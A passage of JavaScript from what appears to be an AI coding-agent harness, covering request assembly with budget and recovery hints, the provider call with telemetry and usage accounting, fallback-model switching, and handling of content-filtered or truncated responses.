      // nor create an assistant prefill / a new generic user request.
      const resultIndex = requestMessages.findLastIndex(
        (message) => message.role === "tool",
      );
      if (resultIndex >= 0) {
        const result = requestMessages[resultIndex];
        const original =
          typeof result.content === "string"
            ? result.content
            : safeStringifyToolResult(result.content);
        let content;
        try {
          const value = JSON.parse(original);
          content = JSON.stringify({
            ...value,
            retainedReadContext: readContext,
          });
          if (value && !Object.hasOwn(value, "retainedReadContext"))
            optionalReadContextId = result.tool_call_id;
        } catch {
          content = original + "\n\n" + readContext.join("\n\n");
        }
        // Enrich only the ephemeral copy. This preserves signed assistant
        // thinking blocks, the last tool result, and the persisted transcript.
        callMessages = requestMessages.map((message, index) =>
          index === resultIndex ? { ...result, content } : message,
        );
      } else {
        // Full compaction can leave only the pinned request. Move that same
        // message after the source data, preserving its metadata and identity.
        const requestIndex = requestMessages.findLastIndex(
          (message) => message.role === "user",
        );
        const request = requestMessages[requestIndex];
        callMessages = [
          ...requestMessages.filter((_, index) => index !== requestIndex),
          ...readContext.map((content) => ({ role: "assistant", content })),
          ...(request ? [request] : []),
        ];
      }
    }
    let dispatchReminder = physicalReminder;
    let revisionStatus;
    const passedDraft = nativeDeliveryRecovery?.takePassedDraft?.();
    if (!deliveryState && draftFeedback?.passed) draftFeedback = undefined;
    if (deliveryState && passedDraft) {
      draftFeedback = {
        files: passedDraft,
        passed: true,
        prompt:
          "Saved draft passed preflight. Independent acceptance is pending. This result applies only to the checked files. If the requested behavior and checks are covered, summarize the evidence and any remaining uncertainty.",
      };
    }
    if (deliveryState && draftFeedback) {
      // The IDE may have saved another revision while the host delivered
      // the check event. Revalidate even a verdict issued in this turn.
      if (
        !(await nativeDeliveryRecovery.matchesDraft(
          draftFeedback.files,
          draftFeedback.importCoverage,
        ))
      ) {
        draftFeedback = undefined;
        correctionIssue = null;
      } else if (draftFeedback.passed && !passedDraft) {
        // A pinned repair request can still describe an older failure. Keep
        // the checked status in this turn's budget hint, without repeating
        // the original notification or persisting it in the transcript.
        revisionStatus =
          "Preflight passed for this revision. Earlier draft feedback applies only to those drafts.";
        if (physicalReminder)
          dispatchReminder = markRuntimeOnlySessionMessage({
            role: "user",
            content: physicalReminder.content + "\n" + revisionStatus,
          });
      } else if (!correctionIssue) {
        const diagnostic =
          !draftFeedback.passed && deliveryState.remainingPhysicalRequests === 1
            ? `Report the unresolved failure accurately: ${JSON.stringify(draftFeedback.issues)}. No edits are available.`
            : draftFeedback.prompt;
        dispatchReminder = markRuntimeOnlySessionMessage({
          role: "user",
          content: [physicalReminder?.content, diagnostic]
            .filter(Boolean)
            .join("\n"),
        });
      }
    }
    if (dispatchReminder) callMessages = [...callMessages, dispatchReminder];
    // Role normalization is request-only: durable history remains unchanged
    // for tool settlement and canonical compaction authority comparisons.
    let projectedUserTaskBinding = currentUserTaskBinding;
    if (typeof options.projectProviderMessages === "function") {
      const projected = projectMessagesWithTaskBinding(
        options.projectProviderMessages,
        callMessages,
        currentUserTaskBinding,
      );
      callMessages = projected.messages;
      projectedUserTaskBinding = projected.taskBinding;
    }
    // Finish request-only compaction before indexing trusted host messages.
    callMessages = projectFileReadProgress(callMessages);
    const contextMemoryTrustedSystemIndexes = [];
    if (deliveryState && !physicalReminder) {
      const remaining = deliveryState.remainingPhysicalRequests;
      if (remaining > 1) {
        callMessages = [
          ...callMessages,
          {
            role: "system",
            content:
              `At the start of this turn, ${remaining} physical requests remain including this one. Retries count. ` +
              (remaining === 2
                ? "This is the last opportunity to use tools. Make any supported edits now. The next request is for reporting only."
                : revisionStatus
                  ? revisionStatus +
                    " Independent acceptance is pending. Finish if all requirements are covered."
                  : hasFileContentChanges
                    ? "Check the saved work against each requirement. A check applies only to the revision it examined. Finish when the work is complete."
                    : "Save a usable draft early and reserve time to verify it."),
          },
        ];
        contextMemoryTrustedSystemIndexes.push(callMessages.length - 1);
      }
    }
    if (correctionIssue) {
      callMessages = [
        ...callMessages,
        {
          role: "system",
          content:
            "The operator checked the revised files and found a remaining failure. " +
            (deliveryState?.remainingPhysicalRequests > 1 &&
            draftFeedback?.prompt
              ? draftFeedback.prompt + " "
              : JSON.stringify(correctionIssue)) +
            (deliveryState?.remainingPhysicalRequests === 1
              ? " Report the unresolved failure accurately. No edits are available."
              : lastCandidateCorrectionTurn
                ? " This is the last model request. Use the updated diagnostic for a confirmed repair or report the unresolved failure."
                : " Use the updated diagnostic to repair the saved candidate now and reserve a turn for the delivery summary.") +
            " Independent acceptance has not run.",
        },
      ];
      contextMemoryTrustedSystemIndexes.push(callMessages.length - 1);
    }
    if (outputLimitRecoveryPending !== null) {
      // A synthetic user turn would replace the protected real task under
      // canonical context pressure. Keep this one-request hint out of history
      // and explicitly admit it as trusted system policy in the next plan.
      callMessages = [
        ...callMessages,
        { role: "system", content: outputLimitRecoveryPending },
      ];
      contextMemoryTrustedSystemIndexes.push(callMessages.length - 1);
      outputLimitRecoveryPending = null;
    }
    if (Number.isFinite(budget.limit)) {
      // consume() already charged this dispatch. The current request may still
      // act even when no further provider request remains. Rebuild this hint
      // after compaction and rejection-only turns; do not persist it in history.
      const furtherRequests = budget.remaining();
      // Keep the stable conversation prefix ahead of this changing counter.
      // The canonical planner protects the last conversational user bundle
      // even when trusted ephemeral system guidance follows it.
      callMessages = [
        ...callMessages,
        {
          role: "system",
          content:
            `Execution budget: this request plus ${furtherRequests} further model requests. ` +
            "For requested changes, reserve requests for implementation, focused validation, and repair or an accurate unfinished-work report. " +
            "Reading or an existing passing baseline does not deliver requested changes. " +
            "For research or monitoring, use the remaining requests for evidence and the requested answer; do not create files just to show activity." +
            (options.reviewChanges === true
              ? changeReviewBudgetNotice(budget, changeReviewState.requested)
              : ""),
        },
      ];
      contextMemoryTrustedSystemIndexes.push(callMessages.length - 1);
    }
    if (prActionTask && !prInvestigationExhausted) {
      callMessages = [
        ...callMessages,
        {
          role: "system",
          content: PR_ACTION_GUIDANCE,
        },
      ];
      contextMemoryTrustedSystemIndexes.push(callMessages.length - 1);
    }
    if (
      !prInvestigationExhausted &&
      (remoteReadLoopGuard.recoveryHint || remoteReadLoopGuard.workflowHint)
    ) {
      callMessages = [
        ...callMessages,
        {
          role: "system",
          content:
            (remoteReadLoopGuard.recoveryHint ||
              remoteReadLoopGuard.workflowHint) +
            (remoteRecoveryTools.length
              ? ` One-turn recovery: ${remoteRecoveryTools.join(", ")} omitted for this request only; availability resumes on the next turn.`
              : ""),
        },
      ];
      contextMemoryTrustedSystemIndexes.push(callMessages.length - 1);
    }
    if (prCloseDirective && !prInvestigationExhausted) {
      callMessages = [
        ...callMessages,
        { role: "system", content: prCloseDirective },
      ];
      contextMemoryTrustedSystemIndexes.push(callMessages.length - 1);
    }
    // The signed delivery checkpoint owns the last tool turn and summary.
    // Generic recovery guidance would promise tools after editing closes.
    const closingDelivery = deliveryState?.remainingPhysicalRequests <= 2;
    if (progressIntervention && !prInvestigationExhausted && !closingDelivery) {
      callMessages = [
        ...callMessages,
        {
          role: "system",
          content:
            progressIntervention.guidance +
            (taskRecoveryTurn && !deliveryReadRecovery
              ? ` Recovery remains active: ${taskRecoveryTools.join(", ")} are omitted until an actionable tool outcome. Where available, continue an unfinished scan or request a new target section with an explicit offset and limit of at most 80 lines. Already reviewed ranges may be paused. New whole-file discovery is paused.`
              : ""),
        },
      ];
      contextMemoryTrustedSystemIndexes.push(callMessages.length - 1);
    }
    if (
      (readToolRecoveryPaused || deliveryReadRecovery) &&
      deliveryState?.remainingPhysicalRequests !== 1 &&
      !prInvestigationExhausted
    ) {
      callMessages = [
        ...callMessages,
        {
          role: "system",
          content:
            (deliveryReadRecovery
              ? "Repeated local inspection returned the same evidence. Use the retained findings to make the requested file change, verify the saved work, or report the precise missing fact. Searches and directory listings are paused for this turn."
              : "Repeated file reads returned the same evidence. Use the retained findings to choose a concrete next action or a focused search. Do not claim the task is complete merely because the file was read.") +
            (cursorReadAvailable
              ? " For this turn, read_file only accepts an exact cursor from a visible unfinished page, retained search result, bounded recovery read or failed edit. Reuse nextRead or recoveryRead unchanged, including its file version and range."
              : readToolRecoveryPaused
                ? " Normal file reads are paused for this turn."
                : ""),
        },
      ];
      contextMemoryTrustedSystemIndexes.push(callMessages.length - 1);
    }
    if (
      readFileLoopGuard.recoveryHint &&
      !closingDelivery &&
      !deliveryReadRecovery &&
      !prInvestigationExhausted
    ) {
      callMessages = [
        ...callMessages,
        { role: "system", content: readFileLoopGuard.recoveryHint },
      ];
      contextMemoryTrustedSystemIndexes.push(callMessages.length - 1);
    }
    if (!hermeticExecution && typeof options.prepareCall === "function") {
      try {
        const hook = await options.prepareCall({
          iteration: budget.consumed,
          cwd: toolContext.cwd,
          sessionId: toolContext.sessionId,
        });
        if (
          hook &&
          typeof hook.systemSuffix === "string" &&
          hook.systemSuffix
        ) {
          callMessages = [
            ...callMessages,
            { role: "system", content: hook.systemSuffix },
          ];
          contextMemoryTrustedSystemIndexes.push(callMessages.length - 1);
        }
        if (hook && typeof hook.userContext === "string" && hook.userContext) {
          // User-originated asynchronous context must remain user authority.
          // In particular, deferred question answers cannot become a trusted
          // system instruction merely because they arrive between iterations.
          callMessages = [
            ...callMessages,
            { role: "user", content: hook.userContext },
          ];
        }
      } catch (_e) {
        if (isFormalBudgetError(_e)) throw _e;
        // prepareCall failures are non-critical — proceed with original messages
      }
    }

    if (prInvestigationExhausted || inspectionSynthesisRequired) {
      callMessages = [
        ...callMessages,
        {
          role: "system",
          content: inspectionSynthesisRequired
            ? "Repeated evidence inspection continued after recovery guidance. This is the final synthesis turn; no tools may execute. " +
              "Answer the user's actual question from the retained observations, in the user's language. " +
              "Distinguish verified facts from unknowns and unfinished actions. A status answer may be supported even when no file was changed. " +
              "Do not claim an issue was closed, a fix was applied, or a workflow passed without successful evidence for that exact action/workflow. " +
              "If an authorized action remains undone, state that explicitly and name the concrete missing prerequisite; do not promise another round of the same queries."
            : PR_INVESTIGATION_EXIT_GUIDANCE,
        },
      ];
      contextMemoryTrustedSystemIndexes.push(callMessages.length - 1);
    }
    if (deliverySynthesisRequired) {
      callMessages = [
        ...callMessages,
        {
          role: "system",
          content:
            (fileReadsStalled
              ? "Repeated file reads made no progress. "
              : "This is the last model turn. ") +
            "The expected files have verified changes. Give the final delivery summary now from the retained evidence. No tools may execute. Explicitly report unfinished work and any checks you did not run.",
        },
      ];
      contextMemoryTrustedSystemIndexes.push(callMessages.length - 1);
      yield {
        type: "iteration-warning",
        message: "Summarizing the saved deliverables before the turn ends.",
      };
    }

    const readProof =
      options.foldDuplicateReads === true ||
      (options.foldDuplicateReads === undefined &&
        process.env.CC_FOLD_DUPLICATE_READS === "1" &&
        !hermeticExecution)
        ? new Map()
        : null;
    callMessages = projectProviderToolResults(
      callMessages,
      readTelemetry,
      readProof,
    );

    // Per-span unified ids (P2 observability): the run-level default attributes
    // stamp session/agent/workflow ids on every span, but turn/prompt ids are
    // per-iteration. A "turn" is one model iteration of the run; "prompt" is the
    // model request within that turn. Normalized through buildTelemetryAttributes
    // so they get the same charset-sanitized + cardinality-bounded treatment as
    // the run-level ids (turn.id correlates with the agent.iteration counter).
    let canonicalProviderContext = null;
    if (options.contextMemorySkipPlanning !== true) {
      const { prepareCanonicalProviderContext, INPUT_ESTIMATE_MARGIN } =
        await import("../lib/context-memory-kernel/provider-context.js");
      canonicalProviderContext = await prepareCanonicalProviderContext(
        callMessages,
        {
          ...options,
          [INPUT_ESTIMATE_MARGIN]: windowObservations?.marginFor(options) || 0,
          provider: options.provider || "ollama",
          ...(independentReviewContext?.active
            ? { contextMemoryRecall: false }
            : {}),
          contextMemoryToolDefinitions:
            getProviderToolDefinitions(iterationToolOptions),
          contextMemoryTrustedSystemIndexes,
          contextMemoryOptionalReadContextId: optionalReadContextId,
          contextMemoryReadProof: readProof,
          contextMemoryDeliveryReminder: dispatchReminder,
          // Independent review uses its existing merged requirement journal and
          // validates every original requirement after planning below.
          contextMemoryRequiredUserBinding: independentReviewContext?.active
            ? null
            : projectedUserTaskBinding,
        },
      );
      if (canonicalProviderContext.plan) {
        callMessages = canonicalProviderContext.messages;
        yield {
          type: "context.plan.created",
          plan: canonicalProviderContext.plan,
          recallDigest: canonicalProviderContext.recall?.digest || null,
        };
      }
    }

    if (
      !canonicalProviderContext?.plan &&
      configuredChatFn &&
      hasDefaultCodingGuidance(callMessages[0])
    ) {
      // A custom adapter can receive the request without chatWithTools.
      callMessages = projectCodingToolGuidance(
        callMessages,
        getProviderToolDefinitions(iterationToolOptions).map(
          (tool) => tool.function.name,
        ),
      );
    }

    if (independentReviewContext?.active) {
      try {
        independentReviewContext.assertRequirementsPreserved(callMessages);
      } catch (error) {
        error.code = "CC_CHANGE_REVIEW_CONTEXT_LOST";
        throw error;
      }
    }

    // Input can arrive while compaction or provider context preparation awaits.
    // Finish their settlement, then hand off before opening a paid call.
    throwIfAborted(signal);
    if (options.shouldYieldToUser?.() === true) {
      await _awaitBackgroundUsageSettlement(
        backgroundSubAgents,
        backgroundUsageFailureState,
      );
      yield* _drainSubAgentUsage(subAgentUsageSink);
      yield { type: "run-ended", runId, reason: "user-input-pending" };
      return;
    }

    const modelIdAttrs = recorder
      ? buildTelemetryAttributes({
          turnId: `${runId}:t${budget.consumed}`,
          promptId: `${runId}:t${budget.consumed}:p`,
        })
      : null;
    throwIfAborted(signal);
    _throwBackgroundUsageFailureState(backgroundUsageFailureState);
    _throwSettledBackgroundUsageFailure(backgroundSubAgents);
    const providerRequestId = _workflowProviderRequestId(
      workflowEffectId,
      "model",
      budget.consumed,
    );
    // Review or checklist continuation can replace a provisional completion.
    // Keep streaming transport but discard live text; only the settled final
    // response is published. This avoids concatenating drafts in IDE clients
    // without buffering unbounded provider output or changing the protocol.
    const outputOptions =
      options.reviewChanges === true ||
      (usesTaskChecklist && hasUnfinishedTaskChecklist)
        ? {
            ...iterationToolOptions,
            onToken:
              typeof options.onToken === "function" ? () => {} : undefined,
            onThinking:
              typeof options.onThinking === "function" ? () => {} : undefined,
          }
        : iterationToolOptions;
    const plannedProviderOptions = canonicalProviderContext?.plan
      ? {
          ...outputOptions,
          contextEngine: null,
          contextMemoryPreplanned: true,
          contextMemorySelectedToolNames:
            canonicalProviderContext.selectedToolNames,
        }
      : outputOptions;
    const requestOptions = providerRequestId
      ? { ...plannedProviderOptions, providerRequestId }
      : plannedProviderOptions;
    // Capture the custom adapter's input or the built-in adapter's final
    // projection. Commit visibility only after a successful model response.
    const readFileRequestContext = { messages: callMessages };
    const inputObservation = canonicalProviderContext?.plan
      ? windowObservations?.begin()
      : null;
    const providerCallOptions = {
      [MODEL_INPUT_PLAN]: canonicalProviderContext?.plan || null,
      [MODEL_INPUT_TOOLS]:
        canonicalProviderContext?.selectedToolDefinitions || null,
      [READ_FILE_REQUEST_CONTEXT]: readFileRequestContext,
      [CONTEXT_WINDOW_OBSERVATION]: inputObservation,
      ...(evolutionIngress !== null
        ? { ...requestOptions, evolutionIngress }
        : requestOptions),
      [LK_MODEL_RETRY]: canSwitchLkModel(),
    };
    const originalExtraTools = requestOptions.extraToolDefinitions;
    if (Array.isArray(originalExtraTools)) {
      const projectedExtraTools = projectMcpToolDefinitions(
        originalExtraTools,
        requestOptions.externalToolExecutors,
      );
      if (projectedExtraTools !== originalExtraTools) {
        const admittedNames = new Set(
          getEffectiveToolDefinitions(requestOptions).map(
            (tool) => tool.function.name,
          ),
        );
        providerCallOptions.extraToolDefinitions = projectedExtraTools.filter(
          (tool) => admittedNames.has(tool.function.name),
        );
      }
    }
    // Compaction can itself dispatch through the diagnostic broker.
    if (nativeDeliveryRecovery?.observeBudget)
      yield* nativeDeliveryRecovery.observeBudget(budget.remaining() + 1);
    const modelUsageCall = {
      type: "model-usage-started",
      callId: _newModelUsageCallId("model"),
      contextEvidence: contextEvidence(callMessages),
      provider: options.provider || "ollama",
      model: options.model || "unknown",
      source: "model",
      ...(providerRequestId
        ? {
            workflowEffectId,
            callSequence: budget.consumed,
            providerRequestId,
            requestIdentitySemantics: "trace-only",
          }
        : {}),
    };
    providerCallOptions[MODEL_INPUT_USAGE_CALL] = modelUsageCall.callId;
    // Resolve before dispatch, including compatibility/skip-planning runs.
    // The panel and persisted transcript use this same request configuration.
    const requestModelProfile =
      canonicalProviderContext?.modelCapabilities ??
      resolveModelCapabilityProfile({
        provider: options.provider || "ollama",
        model: options.model,
        baseUrl: options.baseUrl,
        contextMemoryModelWindowTokens: options.contextMemoryModelWindowTokens,
      });
    // The consumer receives this boundary before `.next()` resumes into the
    // provider call, so a durable append failure can prevent spend.
    yield modelUsageCall;
    // A background child can fail its synchronous settlement write while the
    // parent boundary is being persisted by the host. Re-check at the last
    // synchronous admission point before dispatching this paid call.
    try {
      _throwBackgroundUsageFailureState(backgroundUsageFailureState);
      _throwSettledBackgroundUsageFailure(backgroundSubAgents);
    } catch (backgroundFailure) {
      // The host has already persisted this parent boundary. Close it with the
      // same id before surfacing the detached child's authoritative failure.
      yield {
        type: "model-usage-unknown",
        callId: modelUsageCall.callId,
        provider: modelUsageCall.provider,
        model: modelUsageCall.model,
        source: modelUsageCall.source,
        code: "provider_call_failed",
      };
      throw backgroundFailure;
    }

    let result;
    let providerReceipt = null;
    try {
      result = await _withSpan(
        recorder,
        "agent.model",
        {
          "gen_ai.system": options.provider || "ollama",
          "gen_ai.request.model": options.model || "unknown",
          "agent.iteration": budget.consumed,
          "agent.model.call_id": modelUsageCall.callId,
          ...(modelIdAttrs || {}),
        },
        (span) => {
          const onRetry = providerCallOptions.onStreamRetry;
          if (
            typeof onRetry === "function" ||
            (span && providerCallOptions.strictUsageTelemetry !== true)
          ) {
            providerCallOptions.onStreamRetry = (attempt, error, info = {}) => {
              try {
                span?.addEvent("provider.retry", {
                  "agent.model.call_id": modelUsageCall.callId,
                  "retry.attempt": attempt,
                  "retry.reason": classifyStreamRetryReason(error),
                });
              } catch {
                // Observation must not change the retry or persistence decision.
              }
              return onRetry?.(attempt, error, {
                ...info,
                callId: modelUsageCall.callId,
              });
            };
          }
          return canonicalProviderContext?.admissionEnabled === true
            ? withProviderRequestAdmission(
                {
                  validate: canonicalProviderContext.assertCurrent,
                  check: canonicalProviderContext.assertDispatchOpen,
                  resource: canonicalProviderContext.dispatchResource,
                  target: { provider: options.provider || "ollama" },
                },
                () => llmCall(callMessages, providerCallOptions),
              )
            : llmCall(callMessages, providerCallOptions);
        },
        (span, r) => {
          if (r?.streamFailure) {
            const failure = snapshotProviderFailure(
              r.streamFailure,
              providerStreamErrorDetails(r.streamFailure),
            );
            const category =
              failure?.stream_category || "provider_stream_failure";
            span.recordException(
              { message: "Provider stream failed" },
              category,
            );
            span.setAttribute("error.type", category);
          }
          const t = _usageTokens(r?.usage);
          if (t) {
            if (t.input != null)
              span.setAttribute("gen_ai.usage.input_tokens", t.input);
            if (t.output != null)
              span.setAttribute("gen_ai.usage.output_tokens", t.output);
            // Cache read/write tokens — the prompt-caching hit rate the plan's
            // reliability telemetry cares about.
            if (t.cacheRead != null)
              span.setAttribute("gen_ai.usage.cache_read_tokens", t.cacheRead);
            if (t.cacheWrite != null)
              span.setAttribute(
                "gen_ai.usage.cache_write_tokens",
                t.cacheWrite,
              );
          }
          span.setAttribute(
            "agent.has_tool_calls",
            Array.isArray(r?.message?.tool_calls) &&
              r.message.tool_calls.length > 0,
          );
          // response CONTENT is opt-in (--otlp-content): stamped only when
          // enabled, redacted + length-capped through the same normalizer; the
          // field is entirely absent by default so default OTLP stays unchanged.
          if (options.otlpIncludeContent === true && r?.message?.content) {
            const respAttrs = buildTelemetryAttributes(
              { response: r.message.content },
              { includeContent: true },
            );
            if (respAttrs["content.response"] != null) {
              span.setAttribute(
                "content.response",
                respAttrs["content.response"],
              );
            }
          }
        },
        "model_error",
      );
      readFileLoopGuard.observeVisibleMessages(readFileRequestContext.messages);
      providerReceipt = providerRequestId
        ? _snapshotProviderRequestReceipt(
            result?.providerReceipt,
            providerRequestId,
            modelUsageCall.provider,
          )
        : null;
    } catch (error) {
      // Retain only bounded provider evidence before surfacing the original error.
      const streamError = providerStreamErrorDetails(error);
      const failure = snapshotProviderFailure(error, streamError);
      yield {
        type: "model-usage-unknown",
        callId: modelUsageCall.callId,
        provider: modelUsageCall.provider,
        model: modelUsageCall.model,
        source: modelUsageCall.source,
        code: "provider_call_failed",
        ...(failure ? { failure } : {}),
      };
      const modelRejected = isProviderModelUnavailable(error);
      const nextModel = lkModelCandidates[0];
      if (
        nextModel &&
        !signal?.aborted &&
        (modelRejected || streamError?.category === "upstream_failure")
      ) {
        const fromModel = options.model;
        const provider = options.provider;
        const switchModel =
          canSwitchLkModel() &&
          (deferredLkModelRetries.has(error) ||
            (modelRejected &&
              error.status < 500 &&
              !isTerminalModelFailure(error) &&
              !(error.retryAfterAt > Date.now())));
        const reason = switchModel
          ? "lk-model-unavailable"
          : "lk-model-suggestion";
        notifyProviderFallback({
          from: provider,
          to: provider,
          fromModel,
          toModel: nextModel,
          reason,
          message: switchModel
            ? `LK 模型 ${fromModel} 不可用，正在尝试 ${nextModel}。`
            : `LK 模型 ${fromModel} 不可用。可手动选择 ${nextModel} 后继续。`,
        });
        if (switchModel) {
          throwIfAborted(signal);
          lkModelCandidates.shift();
          const modelDecision = normalizeModelDecision({
            ...options.modelDecision,
            requestedModel: requestedLkModel,
            actualModel: nextModel,
            provider,
            fallbackReason: reason,
          });
          const route = { model: nextModel, modelDecision };
          options = { ...options, ...route };
          effectiveToolOptions = { ...effectiveToolOptions, ...route };
          configuredToolLlm = { ...configuredToolLlm, ...route };
          toolContext.llmOptions = configuredToolLlm;
          compactionOptions = { ...compactionOptions, ...route };
          reportModelDecision(modelDecision);
          continue;
        }
      }
      await _awaitBackgroundUsageSettlement(
        backgroundSubAgents,
        backgroundUsageFailureState,
      );
      throw error;
    }
    if (recorder) recorder.counter("agent.model.calls", 1);
    const msg = result?.message;
    if (hermeticExecution && process.env.CC_VERIFY01_DELIVERY_RECEIPTS === "1")
      yield {
        type: "model-response-summary",
        ...summarizeNativeModelResponse(
          msg,
          budget.consumed,
          result?.finishReason,
        ),
      };

    if (providerReceipt) {
      // Yield the provider-returned identifiers before billable usage. A host
      // that stops after a cost boundary still retains the exact request/effect
      // binding. This is trace evidence only, never an exactly-once assertion.
      yield {
        type: "provider-request-receipt",
        callId: modelUsageCall.callId,
        workflowEffectId,
        callSequence: budget.consumed,
        source: modelUsageCall.source,
        ...providerReceipt,
      };
    }

    // Close the already-persisted call boundary before honoring an abort that
    // raced with a successful provider response. Once the transport returned,
    // dropping this settlement would strand a durable `started` row forever.
    if (_hasCompleteProviderUsage(result?.usage)) {
      yield {
        type: "token-usage",
        callId: modelUsageCall.callId,
        provider: modelUsageCall.provider,
        model: modelUsageCall.model,
        usage: result.usage,
        contextWindow: requestModelProfile.contextWindowTokens,
        windowSource: requestModelProfile.windowSource,
      };
      inputObservation?.settle(result);
    } else {
      changeReviewState.usageKnown = false;
      const failure = snapshotProviderFailure(result?.streamFailure);
      yield {
        type: "model-usage-unknown",
        callId: modelUsageCall.callId,
        provider: modelUsageCall.provider,
        model: modelUsageCall.model,
        source: modelUsageCall.source,
        code: "provider_usage_missing",
        ...(failure ? { failure } : {}),
      };
    }
    throwIfAborted(signal);
    if (
      options.reviewChanges === true &&
      changeReviewState.usageKnown === false
    ) {
      const error = new Error(
        "Change review stopped with unknown provider usage; the task remains incomplete.",
      );
      error.code = "CC_CHANGE_REVIEW_USAGE_UNKNOWN";
      throw error;
    }

    if (result?.streamFailure) {
      await _awaitBackgroundUsageSettlement(
        backgroundSubAgents,
        backgroundUsageFailureState,
      );
      throw result.streamFailure;
    }

    if (result?.finishReason === "content_filter") {
      // Usage has settled above. A provider-filtered round is never a complete
      // answer or an executable tool batch, and must not trigger a fresh call.
      await _awaitBackgroundUsageSettlement(
        backgroundSubAgents,
        backgroundUsageFailureState,
      );
      const error = new Error(
        "The provider filtered this response. No tools from that response were executed; the task remains incomplete.",
      );
      error.code = "CC_MODEL_CONTENT_FILTER";
      throw error;
    }

    if (
      result?.providerTerminationComplete === false &&
      result.finishReason != null &&
      result.finishReason !== "length"
    ) {
      // Explicit ambiguity is not an executable or final provider round.
      // Keep absent-reason compatibility and the separate length policy.
      await _awaitBackgroundUsageSettlement(
        backgroundSubAgents,
        backgroundUsageFailureState,
      );
      const error = new Error(
        "The provider response has an incomplete or ambiguous termination. No tools from that response were executed; the task remains incomplete.",
      );
      error.code = "CC_MODEL_TERMINATION_INCOMPLETE";
      throw error;
    }

    const fallback = readModelFallback(result);
    toolContext.llmOptions = fallback
      ? {
          ...configuredToolLlm,
          ...fallback.route,
          modelDecision: fallback.decision,
        }
      : configuredToolLlm;
    if (fallback) {
      reportModelDecision(fallback.decision);
      const needsCompactionRoute =
        compactionOptions === options ||
        Object.entries(fallback.route).some(
          ([key, value]) => compactionOptions[key] !== value,
        );
      if (
        !hasCustomCompaction &&
        needsCompactionRoute &&
        (!configuredChatFn ||
          (await import("./fallback-model.js")).isCanonicalFallbackChatFn(
            configuredChatFn,
          ))
      ) {
        compactionOptions = {
          ...options,
          ...fallback.route,
          chatFn: undefined,
        };
        delete compactionOptions._autoCompactor;
      }
    } else {
      if (compactionOptions !== options || lastModelDecision !== null) {
        reportModelDecision(
          configuredToolLlm.modelDecision ||
            normalizeModelDecision({
              requestedModel: options.model,
              actualModel: result?.model || options.model,
              provider: options.provider,
            }),
        );
      }
      compactionOptions = options;
    }

    if (nativeDeliveryRecovery?.observeBudget) {
      yield* nativeDeliveryRecovery.observeBudget(budget.remaining(), {
        finalAnswer:
          !msg?.tool_calls?.length &&
          result?.finishReason !== "length" &&
          typeof msg?.content === "string" &&
          Boolean(msg.content.trim()),
      });
    }
    if (deliverySynthesisRequired) {
      if (
        result?.finishReason === "length" ||
        msg?.tool_calls?.length ||
        typeof msg?.content !== "string" ||
        !msg.content.trim()
      ) {
        if (!fileReadsStalled) break;
        const error = new Error(
          "Repeated reads stopped after saving the expected files. The model did not provide a complete summary. Review the saved files to continue.",
        );
        error.code = "CC_AGENT_REPEATED_FILE_READ";
        throw error;
      }
      yield { type: "response-complete", content: msg.content };
      yield { type: "run-ended", runId, reason: "complete" };
      return;
    }

    if (result?.finishReason === "length") {
      // Settle the completed physical request above before any decision. Never
      // execute even syntactically valid calls from an incomplete generation,
      // and never insert its partial assistant/tool group into canonical history.
      const canRecover =
        result.providerTerminationComplete === true &&
        !msg?._truncated &&
        _hasCompleteProviderUsage(result.usage) &&
        !outputLimitRecoveryUsed &&
        budget.hasRemaining() &&
        !prInvestigationExhausted &&
        !inspectionSynthesisRequired;
      if (!canRecover) {
        await _awaitBackgroundUsageSettlement(
          backgroundSubAgents,
          backgroundUsageFailureState,
        );
        const error = new Error(
          "Model output reached its token limit. No tools from that response were executed; the task remains incomplete.",
        );
        error.code = "CC_MODEL_OUTPUT_LIMIT";
        throw error;
      }
      outputLimitRecoveryUsed = true;
      outputLimitRecoveryPending =
        "The previous model response reached its output token limit and was discarded. " +
        "None of its tool calls were executed. Continue from the last confirmed tool results. " +
        "Produce one small, complete operation per response. For large files, write a minimal " +
        "complete scaffold first, then use separate small edit_file calls to add sections. " +
        "Do not resend the entire large file or continue an unfinished JSON fragment. " +
        "If no tools are needed, give a shorter complete answer.";
      yield {
        type: "iteration-warning",
        message:
          "Model output was truncated; requesting one smaller complete step within the remaining budget.",
      };
      // This is a fresh budgeted iteration with new input, never a transport retry.
      continue;
    }

    if (!msg) {
      await _awaitBackgroundUsageSettlement(
        backgroundSubAgents,
        backgroundUsageFailureState,
      );
      yield { type: "response-complete", content: "(No response from LLM)" };
      yield { type: "run-ended", runId, reason: "no-response" };
      return;
    }

    const toolCalls = msg.tool_calls;
    if (prInvestigationExhausted || inspectionSynthesisRequired) {
      // Exactly one synthesis request, even if the provider ignores the empty
      // tool set or a Stop hook normally asks to continue. Settle usage first;
      // do not insert unexecuted calls or turn a safety stop into completion.
      await _awaitBackgroundUsageSettlement(
        backgroundSubAgents,
        backgroundUsageFailureState,
      );
      yield* _drainSubAgentUsage(subAgentUsageSink);
      if (toolCalls?.length) {
        const error = new Error(
          (inspectionSynthesisRequired
            ? "Evidence inspection stopped after repeated unchanged queries; the model did not produce the requested synthesis. "
            : "PR investigation stopped after repeated exploration without an actionable outcome; the task is incomplete. ") +
            "The model requested more tools after the final synthesis instruction. Retained evidence: " +
            (
              taskProgressTracker.checkpointFor(runId) ||
              remoteReadLoopGuard.findingsHint ||
              "No verified findings."
            ).slice(0, 2000),
        );
        error.code = inspectionSynthesisRequired
          ? "CC_AGENT_INSPECTION_STALLED"
          : "CC_AGENT_PR_INVESTIGATION_STALLED";
        throw error;
      }
      yield {
        type: "response-complete",
        content:
          (inspectionSynthesisRequired
            ? ""
            : "PR investigation stopped without completing the task.\n\n") +
          (msg.content ||
            "No actionable outcome was produced; use the retained findings to identify the missing prerequisite."),
      };
      yield {
        type: "run-ended",
        runId,
        reason: inspectionSynthesisRequired
          ? "inspection-synthesis"
          : "pr-investigation-stalled",
      };
      return;
    }
    if (Array.isArray(toolCalls) && toolCalls.length > 0) {
      // Allocate missing provider IDs once, before transcript insertion and
      // any evidence or execution boundary. This is only local correlation,
      // not a provider receipt or an exactly-once execution guarantee.
      const usedIds = new Set();
      for (const call of toolCalls) {
        if (!call || typeof call !== "object") continue;
        if (call.id == null || call.id === "") {
          // Letter-only encoding retains UUID entropy without introducing
          // number-like control IDs into sensitive-data classification.
          const localId = randomUUID()
            .replaceAll("-", "")
            .replace(/[0-9]/g, (digit) =>
              String.fromCharCode(103 + Number(digit)),
            );
          call.id = `cc_tool_${localId}`;
        }
        if (typeof call.id !== "string" || usedIds.has(call.id)) {
          throw new Error("Malformed or duplicate tool call identity");
        }
